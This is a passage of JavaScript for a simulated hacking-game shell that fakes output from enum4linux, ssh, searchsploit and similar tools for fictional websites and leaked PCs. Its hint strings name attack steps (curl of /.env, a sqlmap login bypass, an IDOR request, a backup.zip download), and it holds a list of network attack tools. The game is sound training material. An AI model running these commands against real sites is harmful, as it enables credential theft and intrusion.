      return ['Starting enum4linux (Cyber Desktop simulated)',
        ' ========================== ( Target ' + s.host + ' · ' + (s.ip || '127.0.0.1') + ' ) ==========================']
        .concat(rows.length ? rows : ['(no local users exposed on this service)'],
          [simNote]).join('\n');
    };

    const origSmb = orig('smbclient');
    C.smbclient = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origSmb ? origSmb(a) : '';
      const s = at.site;
      return 'smbclient: ' + s.host + ' (' + (s.ip || '127.0.0.1') + ') port 445 closed — HTTP/HTTPS (80, 443) are open. Try: curl https://' + s.host + '/.env or breach ' + s.host + '\n' + simNote;
    };

    const origFtp = orig('ftp');
    C.ftp = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origFtp ? origFtp(a) : '';
      const s = at.site;
      return 'ftp: connect to ' + s.host + ' (' + (s.ip || '127.0.0.1') + ') port 21: Connection refused (web ports 80/443 open — try curl or breach ' + s.host + ')\n' + simNote;
    };

    const origScp = orig('scp');
    C.scp = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origScp ? origScp(a) : '';
      const s = at.site;
      return 'scp: ' + s.host + ' (' + (s.ip || '127.0.0.1') + ') requires an authenticated shell — run `breach ' + s.host + '` or download web files with `wget https://' + s.host + '/.env`\n' + simNote;
    };

    const origTshark = orig('tshark');
    C.tshark = a => {
      const at = resolveFromArgs(a);
      const curUrl = currentBrowserUrl();
      const target = at || (curUrl ? fakePick(fakeWorld().CW, curUrl, { create: false }) : null);
      if (!target || !target.site) return origTshark ? origTshark(a) : '';
      const s = target.site, ip = s.ip || '127.0.0.1';
      const rows = [
        'Capturing on \'cd0\' (Cyber Desktop browser traffic -> ' + s.host + ' · ' + ip + ')',
        '    1 0.000000 10.14.0.10 -> ' + ip + ' TLSv1.3 Client Hello (SNI=' + s.host + ')',
        '    2 0.001120 ' + ip + ' -> 10.14.0.10 TLSv1.3 Server Hello, Certificate (CN=' + s.host + ')',
        '    3 0.002450 10.14.0.10 -> ' + ip + ' HTTP/1.1 GET / HTTP/1.1'
      ];
      rows.push('    4 0.003810 ' + ip + ' -> 10.14.0.10 HTTP/1.1 200 OK (' + s.brand + ')');
      rows.push(simNote);
      return rows.join('\n');
    };

    const origSearchsploit = orig('searchsploit');
    C.searchsploit = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origSearchsploit ? origSearchsploit(a) : '';
      const s = at.site;
      return [
        'Exploits & checks mapped to ' + s.host + ' (' + (s.ip || '127.0.0.1') + ')',
        '----------------------------------------------------------------------',
        '  1. /.env credential disclosure               | curl https://' + s.host + '/.env',
        '  2. /login SQL injection auth bypass          | sqlmap -u "https://' + s.host + '/login?u=1&p=1"',
        '  3. /api/orders/<id> IDOR                     | curl https://' + s.host + '/api/orders/' + (s.orders && s.orders[0] ? s.orders[0].id : 1001),
        '  4. ' + s.adminPath + '/backup.zip exposure  | wget https://' + s.host + s.adminPath + '/backup.zip',
        '  Full interactive engagement:  breach ' + s.host,
        simNote
      ].filter(Boolean).join('\n');
    };

    const origTelnet = orig('telnet');
    C.telnet = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origTelnet ? origTelnet(a) : '';
      const s = at.site, port = pos(a).find(x => /^\d{2,5}$/.test(x)) || '80';
      return 'Trying ' + (s.ip || '127.0.0.1') + '...\nConnected to ' + s.host + ' on port ' + port + '.\nServer: nginx/1.24.0 (' + s.brand + ')\n' + simNote;
    };

    const origSsh = orig('ssh');
    C.ssh = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origSsh ? origSsh(a) : '';
      const s = at.site;
      return 'The authenticity of host \'' + s.host + ' (' + (s.ip || '127.0.0.1') + ')\' can\'t be established.\n' +
        'ED25519 key fingerprint is SHA256:SimulatedCyberDesktopHostKey' + (s.token || '0000') + '.\n' +
        'To open a full interactive shell on this site\'s simulated box, run:  breach ' + s.host + '\n' + simNote;
    };

    /* Windows PowerShell & CMD networking commands mapped to every Cyber Desktop browser website too */
    const origIwr = orig('invoke-webrequest');
    C['invoke-webrequest'] = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origIwr ? origIwr(a) : C.curl(a);
      const s = at.site, r = serveTarget(at, 'GET'), body = String(r.body == null ? '' : r.body);
      return [
        'StatusCode        : ' + (r.status || 200),
        'StatusDescription : ' + ({ 200: 'OK', 302: 'Found', 403: 'Forbidden', 404: 'Not Found' }[r.status] || 'OK'),
        'Content           : ' + body.slice(0, 4000),
        'RawContentLength  : ' + body.length,
        'Headers           : {[Content-Type, ' + (r.type || 'text/html') + ']}',
        'Uri               : https://' + s.host + (at.path || '/'),
        simNote
      ].join('\n');
    };
    C.iwr = a => C['invoke-webrequest'](a);

    const origIrm = orig('invoke-restmethod');
    C['invoke-restmethod'] = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origIrm ? origIrm(a) : '';
      const r = serveTarget(at, 'GET');
      return String(r.body == null ? '' : r.body);
    };
    C.irm = a => C['invoke-restmethod'](a);

    const origTestConn = orig('test-connection');
    C['test-connection'] = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origTestConn ? origTestConn(a) : C.ping(a);
      return C.ping(a);
    };
    const origTnc = orig('test-netconnection');
    C['test-netconnection'] = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origTnc ? origTnc(a) : '';
      const s = at.site, port = flagVal(a, ['-Port', '-port']) || '443';
      return ['ComputerName           : ' + s.host,
        'RemoteAddress          : ' + (s.ip || '127.0.0.1'),
        'RemotePort             : ' + port,
        'PingSucceeded          : True',
        'TcpTestSucceeded       : True',
        simNote].join('\n');
    };
    C.tnc = a => C['test-netconnection'](a);

    const origResolveDns = orig('resolve-dnsname');
    C['resolve-dnsname'] = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origResolveDns ? origResolveDns(a) : '';
      const s = at.site;
      return 'Name                           Type   TTL   Section    IPAddress\n' +
        '----                           ----   ---   -------    ---------\n' +
        s.host.padEnd(30) + ' A      300   Answer     ' + (s.ip || '127.0.0.1') + '\n' + simNote;
    };

    const origTracert = orig('tracert');
    C.tracert = a => {
      const at = resolveFromArgs(a);
      if (!at || !at.site) return origTracert ? origTracert(a) : '';
      return C.traceroute(a);
    };
    C.pathping = a => C.tracert(a);

    /* ---- the sanctuary rule: every site tool in this shell refuses church websites -------------------------- */
    /* A church site answers no scan, no dump, no lookup and no shell. The command is not run at all: the bells
       ring for thirty seconds instead. Random `web`/`virus` picks were already moved to an ordinary site by
       resolveFromArgs, so only naming a sanctuary on purpose can ring the bells. */
    const SANCTUARY_TOOLS = ['curl', 'wget', 'ping', 'dig', 'nslookup', 'host', 'whois', 'traceroute', 'nmap', 'masscan',
      'whatweb', 'nikto', 'gobuster', 'ffuf', 'dirb', 'dirbuster', 'sqlmap', 'hydra', 'wpscan', 'openssl', 'nc',
      'feroxbuster', 'wfuzz', 'lynx', 'subfinder', 'amass', 'smbclient', 'ftp', 'scp', 'tshark', 'searchsploit', 'telnet', 'ssh'];
    SANCTUARY_TOOLS.forEach(name => {
      const inner = C[name];
      if (typeof inner !== 'function') return;
      C[name] = function (a) {
        const args = a || [];
        /* a whole-range scan (`nmap 10.14.0.0/16`) is not aimed at one church, and its own branch lists every site */
        if (/^\d{1,3}(?:\.\d{1,3}){3}\/\d+$/.test(pickTargetToken(args) || '')) return inner(a);
        let at = null;
        try { at = resolveFromArgs(args); } catch (e) { at = null; }
        if (at && at.site && (at.church || isChurchSite(at.site))) return sanctuary(name, at.site);
        return inner(a);
      };
    });

    C.virus = a => virusCommand((a || []).join(' '));
    C.antivirus = C.virus;
    C.git = a => {
      const res = runGitArgs(a || []);
      return res == null ? 'git: MoundHub repository store is not loaded yet.' : res;
    };
  }

  /* ---- the app's bundled terminal tools: ripgrep, fd, jq and sd ------------------------------------------------ */
  /* These are the small native tools Moundshroud ships (engines/micro), and the shell answers to the same names so a
     habit learned in a terminal works here too. rg and fd read the app's files; jq and sd work on a file in the shell
     or on JSON text you paste. sd only prints its result — nothing is written unless you redirect it yourself. */
  async function microCommand(name, rest) {
    const w = argvOf(rest);
    const post = async (ep, body) => {
      try {
        const r = await fetch('/api/micro/' + ep, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
        return await r.json();
      } catch (e) { return { ok: false, error: String(e && e.message || e) }; }
    };
    const fileText = rel => {
      const want = normRel(rel || '');
      const files = workFiles();
      return want && want in files ? files[want] : null;
    };
    if (name === 'rg') {
      if (!w[0]) return 'rg <pattern> [dir]   — search the app';
      const r = await post('rg', { q: w[0], dir: w[1] || '.', max: 200 });
      if (!r || r.ok === false) return 'rg: ' + r.error;
      return (r.hits || []).map(h => (h.rel || h.file) + ':' + (h.line || 0) + ':' + (h.text || '')).join('\n') || '(no matches)';
    }
    if (name === 'fd') {
      const r = await post('fd', { dir: w[1] || '.', pattern: w[0] || '.', max: 300 });
      if (!r || r.ok === false) return 'fd: ' + r.error;
      return (r.files || []).map(f => f.rel || f.file || f).join('\n') || '(nothing found)';
    }
    if (name === 'jq') {
      if (!w[0]) return 'jq <filter> [file]   — e.g. jq .length web/phone-manifest.json';
      const src = w[1] ? fileText(w[1]) : null;
      const input = src != null ? src : w.slice(1).join(' ');
      if (!input) return 'jq: give it a JSON file in this shell, or JSON text.';
      const r = await post('jq', { input, filter: w[0], raw: true });
      if (!r || r.ok === false) return 'jq: ' + r.error;
      return String(r.output || '').replace(/\n$/, '');
    }
    if (name === 'sd') {
      if (w.length < 3) return 'sd <find> <replace> <file>   — shows the result, writes nothing';
      const text = fileText(w[2]);
      if (text == null) return 'sd: “' + w[2] + '” is not a file in this shell.';
      const r = await post('sd', { input: text, find: w[0], replace: w[1] });
      if (!r || r.ok === false) return 'sd: ' + (r && r.error || 'failed');
      return String(r.output || '').slice(0, 6000) + '\n\n(preview — nothing was written)';
    }
    return name + ': unknown tool';
  }

  /* a stable pretend host key for a leaked PC, so `ssh` shows the same fingerprint twice */
  function pcFingerprint(ip) {
    let h = 2166136261;
    for (let i = 0; i < String(ip).length; i++) { h ^= String(ip).charCodeAt(i); h = Math.imul(h, 16777619); }
    return (h >>> 0).toString(36) + 'SimulatedLeakedHostKey';
  }
  /* opening a session on a leaked user PC: the welcome text, the one-off payout, and the prompt switch */
  function pcOpen(pc, who) {
    pcSession = A.cyberPcs.shell(pc, who);
    try { A.cyberBank?.once('pc:' + pc.ip, 140, 'Remote access: ' + pc.hostname + ' (' + pc.ip + ')', 'host', 'targets'); } catch (e) { }
    return 'Welcome to ' + pc.os + ' (' + pc.hostname + ')\n' +
      'Logged in as ' + who + '. Last login: ' + pc.owner.last + ' from ' + pc.ip + '.\n' +
      'Difficulty: ' + (pc.tier || 'medium') + ' · the FLAG is at /root/flag.txt' +
      (pc.tier === 'extremely-easy' ? ' (and in ~/flag.txt)' : '') + '.\n' +
      'This is ' + pc.name + '\'s own PC — ' + Object.keys(pc.files).length + ' files in ~, including Documents/work and Documents/personal.\n' +
      'Try: ls · cat Desktop/passwords.txt · cat secrets-work.txt · cat Documents/work/root-access.txt · help · exit';
  }

  /* ---- the two commands that leave the app's own disk: a site's leaked user table, and a PC behind one of its IPs --- */
  /* The player's shell and mcode's /code both go through these, so a command typed here and a step mcode runs answer
     exactly the same way. They return the text; the caller prints it and sets the prompt. */
  function leakedFor(want) {
    const key = String(want == null ? '' : want).trim();
    const { CW } = fakeWorld();
    const hit = key ? fakePick(CW, key, { create: true }) : null;
    if (hit && hit.site && isChurchSite(hit.site)) return { text: sanctuary('leaked', hit.site) };
    if (!hit || !hit.site) return { text: 'leaked <host>: name a website from the browser — leaked bank · leaked web · leaked virus · leaked current' };
    const users = A.cyberPcs.roster(hit.site);
    return {
      text: 'LEAKED USERS · ' + hit.site.host + ' (' + hit.site.brand + ') · ' + users.length + ' accounts\n' +
        'Read it in the browser too: https://' + hit.site.host + '/dump/users.csv\n\n' + A.cyberPcs.table(hit.site) +
        '\n\nEvery IP above is a machine on the simulated network:\n' +
        '  nmap ' + users[0].ip + '\n' +
        '  ssh ' + users[0].handle + '@' + users[0].ip + '   (the password is the password column)\n' +
        '\nEach PC has the same tier as the site that leaked it: nmap names it, and the flag is at /root/flag.txt\n' +
        '(home on the softest tier). The way up to root differs per tier: sudo, su, docker or SUID.'
    };
  }
  /* `ssh [user@]<leaked ip> [password]`: with the password inline it logs straight in and the PC's shell takes over;
     without it the shell asks, exactly as ssh does. Returns null when no leaked PC has that address. */
  function sshFor(rest) {
    const args = String(rest == null ? '' : rest).trim().split(/\s+/).filter(Boolean).filter(x => !x.startsWith('-'));
    const targetArg = args[0] || '';
    const pcw = targetArg ? A.cyberPcs.find(targetArg.replace(/^[^@]+@/, '')) : null;
    if (!pcw) return null;
    const userArg = /@/.test(targetArg) ? targetArg.split('@')[0] : '';
    const inline = args[1] || '';
    const check = inline ? A.cyberPcs.login(pcw, userArg, inline) : null;
    if (check && check.ok) return { text: pcOpen(pcw, check.user), session: !!pcSession };
    if (check) return { text: check.why };
    pcAuth = { pc: pcw, user: userArg || pcw.user, tries: 0 };
    return {
      prompt: 'password: ',
      text: 'The authenticity of host \'' + pcw.ip + ' (' + pcw.hostname + ')\' can\'t be established.\n' +
        'ED25519 key fingerprint is SHA256:' + pcFingerprint(pcw.ip) + '.\n' +
        'This machine belongs to ' + pcw.name + ' (' + pcw.owner.role + ', ' + pcw.owner.city + ').\n' +
        (userArg ? '' : 'Accounts on it: ' + pcw.user + ', root.   ') +
        'The password is in the site dump: curl -s https://' + pcw.site.host + '/dump/users.csv\n' +
        pcAuth.user + '@' + pcw.ip + '\'s password: '
    };
  }

  /* the room's own tree, in the shape the Python and file runners read */
  function langContext() {
    const rShell = roomShellId();
    let ctx = { shell: rShell, tree: {}, cwd: [], home: ['home', 'moundshroud'] };
    try {
      if (room && room.snapshot) {
        const snap = room.snapshot();
        const cwd = Array.isArray(snap.cwd) ? snap.cwd.slice() : String(snap.cwd || '').replace(/^[A-Za-z]:/, '').replace(/\\/g, '/').split('/').filter(Boolean);
        ctx = { shell: rShell, tree: snap.tree || {}, cwd, home: ['home', shellIdentity()] };
      }
    } catch (e) { }
    /* `python3 x.py > out.txt` writes into this shell's own tree, and `node a.js && echo ok` hands the shell half back */
    ctx.write = (path, text, append) => writeShellFile(path, text, append);
    ctx.shellRun = line => {
      try { return room ? String(room.run(line) || '') : ''; } catch (e) { return shellType + ': ' + String(e && e.message || e); }
    };
    /* after a shell half of a && chain ran, the language half must see the files it just wrote */
    ctx.refresh = () => {
      try {
        const snap = room && room.snapshot ? room.snapshot() : null;
        if (!snap) return;
        ctx.tree = snap.tree || {};
        ctx.cwd = Array.isArray(snap.cwd) ? snap.cwd.slice() : String(snap.cwd || '').split('/').filter(Boolean);
      } catch (e) { }
    };
    /* A breach range is a simulated target: `import requests` in Python reaches the same fake server curl does,
       and ticks the same objectives. With no range open there is no host to answer, so Python stays sealed. */
    if (breach && typeof breach.http === 'function') {
      ctx.host = typeof breach.host === 'function' ? breach.host() : '';
      ctx.hostCall = (fn, args) => {
        if (String(fn) === 'host') return String(ctx.host || '');
        if (String(fn) !== 'http') throw new Error('unknown request: ' + fn);
        let req = {};
        try { req = JSON.parse(String(args || '{}')); } catch (e) { throw new Error('bad request from python'); }
        const r = breach.http(req.method || 'GET', req.url || '', { headers: req.headers || {}, body: req.body == null ? '' : req.body });
        return JSON.stringify(r);
      };
    }
    return ctx;
  }

  function resolveSandboxPath(arg) {
    const clean = String(arg || '').trim().replace(/^["']|["']$/g, '').replace(/\\/g, '/');
    if (!clean) return '';
    if (clean.startsWith('~/')) return clean.replace(/^~\/(?:sandbox\/|case\/)?/i, '');
    if (/^\/(?:sandbox|case)\//i.test(clean)) return clean.replace(/^\/(?:sandbox|case)\//i, '');
    if (clean.startsWith('/')) return clean.replace(/^\/+/, '');
    const cur = cwdParts();
    const parts = cur.concat(clean.split('/'));
    const out = [];
    for (const p of parts) {
      if (!p || p === '.') continue;
      if (p === '..') out.pop();
      else out.push(p);
    }
    return out.join('/');
  }

  function findSandboxMedia(arg) {
    if (!sandboxData || !Array.isArray(sandboxData.media)) return null;
    const rel = resolveSandboxPath(arg).toLowerCase();
    const bare = String(arg || '').trim().replace(/^["']|["']$/g, '').split(/[\\/]/).pop().toLowerCase();
    return sandboxData.media.find(m =>
      String(m.path || '').toLowerCase() === rel ||
      String(m.filename || '').toLowerCase() === bare ||
      String(m.path || '').toLowerCase().endsWith('/' + rel)
    ) || null;
  }

  function findSandboxVault(arg) {
    if (!sandboxData || !sandboxData.vaults) return null;
    const rel = resolveSandboxPath(arg).toLowerCase();
    const bare = String(arg || '').trim().replace(/^["']|["']$/g, '').split(/[\\/]/).pop().toLowerCase();
    for (const [k, v] of Object.entries(sandboxData.vaults)) {
      if (k.toLowerCase() === rel || k.toLowerCase().endsWith('/' + bare) || k.split('/').pop().toLowerCase() === bare) return v;
    }
    return null;
  }

  function unlockVaultEntry(vault) {
    sandboxUnlocked.add(vault.path);
    sandboxData.files[vault.path] = vault.decrypted;
    if (room && room.applyFiles) {
      try { room.applyFiles({ ['sandbox/' + vault.path]: vault.decrypted }, []); } catch (e) { }
    }
    return '🔓 DECRYPTED: ' + vault.path + '\n\n' + vault.decrypted;
  }

  async function sandboxCommand(rawLine) {
    const trimmed = String(rawLine || '').trim();
    const sp = trimmed.search(/\s/);
    const cmd = (sp < 0 ? trimmed : trimmed.slice(0, sp)).toLowerCase();
    const rest = sp < 0 ? '' : trimmed.slice(sp + 1).trim();
    const st = sandboxStore();
    const med = sandboxMedia();

    /* Global commands available in any scope mode */
    if (cmd === 'sandbox') {
      const sub = rest.toLowerCase();
      if (!sub || sub === 'on') { await setScope('sandbox'); return ''; }
      if (sub === 'off' || sub === 'app') { await setScope('app'); return ''; }
      if (sub === 'drama' || sub === 'flags') { await setScope('sandbox', { silent: true }); setSandboxWorld('drama'); return ''; }
      if (sub === 'mystery' || sub === 'murder') { await setScope('sandbox', { silent: true }); setSandboxWorld('mystery'); return ''; }
      if (sub === 'breach' || sub === 'pentest' || sub === 'range') { await setScope('sandbox', { silent: true }); setSandboxWorld('breach'); return ''; }
      if (sub === 'scramble' || sub === 'random' || sub === 'randomize') { await setScope('sandbox', { silent: true }); scrambleSandbox(); return ''; }
      if (sub.startsWith('seed ')) {
        const value = sub.slice(5).trim();
        if (!value) return 'Usage: sandbox seed <number or any text>';
        await setScope('sandbox', { silent: true });
        jumpToSeed(value);
        return '';
      }
      if (sub === 'shop' || sub === 'store' || sub === 'bazaar') return await openHiddenWikiStore();
      return 'Sandbox commands:\n' +
        '  sandbox drama       open Drama PC Sandbox (24 photos, 8 vaults, 44 flags)\n' +
        '  sandbox mystery     open Murder Mystery Sandbox (7 suspects, 20 evidence photos)\n' +
        '  sandbox breach      open Breaching Sandbox (breach, targets, range, guide, paths, juice, solve)\n' +
        '  sandbox scramble    randomize a brand-new seed with fresh cast, passwords & flags\n' +
        '  sandbox seed <N|text>  jump to any seed — a number, or any words (the same words open the same world)\n' +
        '  sandbox shop        open The Hidden Wiki Flag Bazaar to spend Flag Points\n' +
        '  sandbox off         return to App only mode';
    }
    if (cmd === 'shop' || cmd === 'store' || cmd === 'bazaar') {
      return await openHiddenWikiStore();
    }
    if (cmd === 'notes' || cmd === 'note') {
      await openNotes();
      return '';
    }
    if (cmd === 'theme') {
      if (!st) return 'theme: Flag Store still loading.';
      if (!rest) {
        const cur = st.activeTheme();
        return 'Active MoundShell theme: ' + cur.name + '\nAvailable: default, amber, crimson, matrix, cyberpunk, void, solar, ice (unlock on The Hidden Wiki → Flag Bazaar with `shop`).';
      }
      const res = st.equipTheme(rest);
      applyShellTheme();
      return res.message;
    }
    if (cmd === 'badge' || cmd === 'handle') {
      if (!st) return 'badge: Flag Store still loading.';
      if (!rest) {
        const cur = st.activeBadge();
        return 'Active handle: ' + cur.label + '\nChoices: default, ghost, detective, shadow, viper (unlock on The Hidden Wiki → Flag Bazaar with `shop`).';
      }
      const res = st.equipBadge(rest);
      syncChrome();
      return res.message;
    }

    if (scopeMode !== 'sandbox' || !sandboxData) return null;

    /* Photo Viewer & EXIF Forensics (supports Linux xdg-open, macOS open, Windows start, PowerShell Invoke-Item/ii, view, img, display, preview, eog, feh, sxiv) */
    if (cmd === 'open' || cmd === 'xdg-open' || cmd === 'start' || cmd === 'invoke-item' || cmd === 'ii' || cmd === 'view' || cmd === 'img' || cmd === 'display' || cmd === 'preview' || cmd === 'eog' || cmd === 'feh' || cmd === 'sxiv') {
      if (!rest) {
        return 'Usage: ' + cmd + ' <path-to-file-or-photo>\nExplore the filesystem with `ls -la`, `cd`, `find`, or `tree` to discover files and hidden photos.';
      }
      const m = findSandboxMedia(rest);
      if (m) {
        sandboxDiscovered.add(m.path);
        const opened = med && med.openViewer ? med.openViewer(m, [m], {
          onSubmitFlag: code => {
            if (!st) return { ok: false, message: 'Store loading.' };
            const r = st.submitFlag(code, sandboxData.world, sandboxData.seed, sandboxData.flags);
            syncChrome();
            return r;
          }
        }) : false;
        return (opened ? '📸 Opened Photo Forensics Viewer: ' + m.path + '  (Use 🔍 Loupe, ◐ Boost, 📐 Edges, RGB channels, Brightness/Contrast sliders, or 🟣 UV to spot the hidden flag!)\n' : '') +
          'Caption: ' + (m.caption || '') + '\nCaptured: ' + (m.exifDate || '') + ' · Camera: ' + (m.camera || '') +
          (m.gps ? '\nGPS: ' + m.gps : '') + (m.clue ? '\nForensic Clue: ' + m.clue : '');
      }
      const rel = resolveSandboxPath(rest);
      if (sandboxData.files[rel] != null) return sandboxData.files[rel];
      return cmd + ': cannot open \'' + rest + '\': No such file or photo.';
    }

    if (cmd === 'exif' || cmd === 'exiftool') {
      if (!rest) return 'Usage: exif <photo-path>';
      const m = findSandboxMedia(rest);
      if (!m) return 'exif: \'' + rest + '\' is not a recognized image file.';
      return [
        '======== EXIF / METADATA DUMP ========',
        'File Path:    ' + m.path,
        'Dimensions:   960 x 640 (sRGB)',
        'Camera Model: ' + (m.camera || 'iPhone 16 Pro'),
        'Date/Time:    ' + (m.exifDate || 'Unknown'),
        'GPS Coords:   ' + (m.gps || 'Not tagged'),
        'Caption:      ' + (m.caption || '—'),
        'Comment:      ' + (m.exifComment || 'Visual watermark embedded — run `open ' + m.path + '` to inspect.'),
        m.clue ? ('Lead:         ' + m.clue) : '',
        '======================================'
      ].filter(Boolean).join('\n');
    }

    if (cmd === 'unlock' || cmd === 'decrypt') {
      const parts = rest.match(/(?:"[^"]*"|'[^']*'|\S+)/g) || [];
      if (parts.length < 2) {
        const locked = Object.values(sandboxData.vaults || {}).filter(v => !sandboxUnlocked.has(v.path));
        return 'Usage: unlock <vault-file> <password>\nLocked vaults remaining (' + locked.length + '):\n' +
          (locked.length ? locked.map(v => '  ' + v.path + '  (Hint: ' + v.hint + ')').join('\n') : '  (all vaults unlocked!)');
      }
      const target = parts[0].replace(/^["']|["']$/g, '');
      const pass = parts.slice(1).join(' ').replace(/^["']|["']$/g, '');
      const v = findSandboxVault(target);
      if (!v) return 'unlock: no encrypted vault at \'' + target + '\'.';
      if (sandboxUnlocked.has(v.path)) return 'Vault ' + v.path + ' is already unlocked:\n\n' + v.decrypted;
      if (pass.toLowerCase() !== String(v.password).toLowerCase()) {
        return '✗ Wrong password for ' + v.path + '.\nHint: ' + v.hint;
      }
      return unlockVaultEntry(v);
    }

    if (cmd === 'flag' || (cmd === 'submit' && !breach)) {
      if (!st) return 'flag: Flag Store still loading.';
      const res = st.submitFlag(rest, sandboxData.world, sandboxData.seed, sandboxData.flags);
      syncChrome();
      const found = st.foundFlagsFor(sandboxData.world, sandboxData.seed).size;
      const tot = sandboxData.flags.length;
      return res.message + (res.ok ? '\nProgress on Seed #' + sandboxData.seed + ': ' + found + '/' + tot + ' flags · Type `shop` to spend points on The Hidden Wiki!' : '');
    }

    if (cmd === 'flags') {
      if (!st) return 'flags: Flag Store still loading.';
      const found = st.foundFlagsFor(sandboxData.world, sandboxData.seed);
      const tot = sandboxData.flags.length;
      return [
        '🚩 FLAG POINTS BALANCE: ' + st.points() + ' pts  (Total earned: ' + st.state().totalEarned + ' · Multiplier: ' + st.state().multiplier + 'x)',
        'Seed #' + sandboxData.seed + ' (' + sandboxData.world + '): ' + found.size + ' / ' + tot + ' flags redeemed',
        found.size ? 'Found on this seed:\n  ' + [...found].join('\n  ') : 'No flags redeemed on this seed yet — open photos (`open <photo>`) or unlock vaults (`unlock`)!',
        'Spend Flag Points anytime on The Hidden Wiki → Flag Bazaar (`shop`).'
      ].join('\n');
    }

    /* Flag Bazaar Unlockable Power Tools */
    if (cmd === 'gallery') {
      if (!st || !st.owns('gallery_pro')) {
        return '🔒 `gallery` (Photo Contact Sheet Wall) is locked! Unlock it for 4 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      const foundList = sandboxData.media.filter(m => sandboxDiscovered.has(m.path));
      if (!foundList.length) {
        return '📸 Your Photo Contact Sheet is empty — find photos in the files first and open them with `open <path>` to pin them to your forensic wall!';
      }
      if (med && med.openGallery) {
        med.openGallery(foundList, {
          onSubmitFlag: code => { const r = st.submitFlag(code, sandboxData.world, sandboxData.seed, sandboxData.flags); syncChrome(); return r; }
        });
      }
      return '📸 Opened Photo Contact Sheet (' + foundList.length + ' discovered photo' + (foundList.length === 1 ? '' : 's') + ' / ' + sandboxData.media.length + ' on disk).';
    }

    if (cmd === 'radar') {
      if (!st || !st.owns('flag_radar')) {
        return '🔒 `radar` (Folder Flag Radar) is locked! Unlock it for 5 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      const found = st.foundFlagsFor(sandboxData.world, sandboxData.seed);
      const byFolder = new Map();
      for (const f of sandboxData.flags) {
        const dir = f.folder || '.';
        if (!byFolder.has(dir)) byFolder.set(dir, { total: 0, left: 0 });
        const rec = byFolder.get(dir);
        rec.total++;
        if (!found.has(f.code.toUpperCase())) rec.left++;
      }
      const rows = [...byFolder.entries()].sort((a, b) => b[1].left - a[1].left).map(([dir, r]) => {
        const icon = r.left === 0 ? '✅ CLEAR' : r.left >= 4 ? '🔥 HOT  ' : '📡 WARM ';
        return '  ' + icon + '  ' + dir.padEnd(32) + '  ' + r.left + ' unfound / ' + r.total + ' total';
      });
      return '📡 FOLDER FLAG RADAR — Seed #' + sandboxData.seed + '\n' + rows.join('\n');
    }

    if (cmd === 'crack') {
      if (!st || !st.owns('crack_kit')) {
        return '🔒 `crack` (Vault Password Cracker) is locked! Unlock it for 3 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      if (!rest) return 'Usage: crack <vault-file>';
      const v = findSandboxVault(rest);
      if (!v) return 'crack: no locked vault found at \'' + rest + '\'.';
      return '🗝️ Running dictionary attack on ' + v.path + '...\n  [████████████████████] 100% — KEY RECOVERED: "' + v.password + '"\n\n' + unlockVaultEntry(v);
    }

    if (cmd === 'masterkey') {
      if (!st || !st.owns('master_key')) {
        return '🔒 `masterkey` requires the Zero-Day Master Key (25 Flag Points on The Hidden Wiki → Flag Bazaar — `shop`).';
      }
      if (!rest) return 'Usage: masterkey <vault-file>';
      const v = findSandboxVault(rest);
      if (!v) return 'masterkey: no locked vault found at \'' + rest + '\'.';
      return '👑 ZERO-DAY MASTER KEY BYPASS APPLIED!\n\n' + unlockVaultEntry(v);
    }

    if (cmd === 'autodecode') {
      if (!st || !st.owns('autodecode')) {
        return '🔒 `autodecode` is locked! Unlock it for 6 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      if (!rest) return 'Usage: autodecode <file>';
      const rel = resolveSandboxPath(rest);
      const raw = sandboxData.files[rel];
      if (raw == null) return 'autodecode: file not found: ' + rest;
      const txt = raw.trim();
      if (/^[0-9a-fA-F\s]+$/.test(txt) && txt.replace(/\s+/g, '').length >= 16) {
        const bytes = txt.replace(/\s+/g, '').match(/.{1,2}/g) || [];
        return '⚡ Auto-detected HEX encoding:\n' + bytes.map(b => String.fromCharCode(parseInt(b, 16))).join('');
      }
      if (/^[A-Za-z0-9+/=\r\n]+$/.test(txt) && txt.length >= 16) {
        try {
          const dec = typeof Buffer !== 'undefined' ? Buffer.from(txt, 'base64').toString('utf8') : decodeURIComponent(escape(atob(txt)));
          if (/[\x20-\x7e]{8,}/.test(dec)) return '⚡ Auto-detected BASE64 encoding:\n' + dec;
        } catch (e) { }
      }
      const r13 = txt.replace(/[a-zA-Z]/g, c => { const b = c <= 'Z' ? 65 : 97; return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b); });
      return '⚡ Auto-decoded ROT13:\n' + r13;
    }

    if (cmd === 'triage') {
      if (!st || !st.owns('forensics_pro')) {
        return '🔒 `triage` (Executive Triage Suite) is locked! Unlock it for 8 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      const locked = Object.values(sandboxData.vaults || {}).map(v => '  [' + (sandboxUnlocked.has(v.path) ? 'OPEN' : 'LOCK') + '] ' + v.path);
      const dots = Object.keys(sandboxData.files).filter(p => /(?:^|\/)\./.test(p)).map(p => '  ' + p);
      const encoded = Object.keys(sandboxData.files).filter(p => /\.(?:b64|hex)$|rot13/i.test(p)).map(p => '  ' + p);
      return [
        '🧰 EXECUTIVE FORENSIC TRIAGE REPORT — ' + sandboxData.title + ' (Seed #' + sandboxData.seed + ')',
        'Total files: ' + Object.keys(sandboxData.files).length + ' · Photos: ' + sandboxData.media.length + ' · Vaults: ' + locked.length,
        '',
        'Encrypted Vaults:\n' + (locked.join('\n') || '  (none)'),
        '',
        'Hidden Dotfiles & Folders:\n' + (dots.slice(0, 15).join('\n') || '  (none)'),
        '',
        'Encoded Blobs:\n' + (encoded.join('\n') || '  (none)')
      ].join('\n');
    }

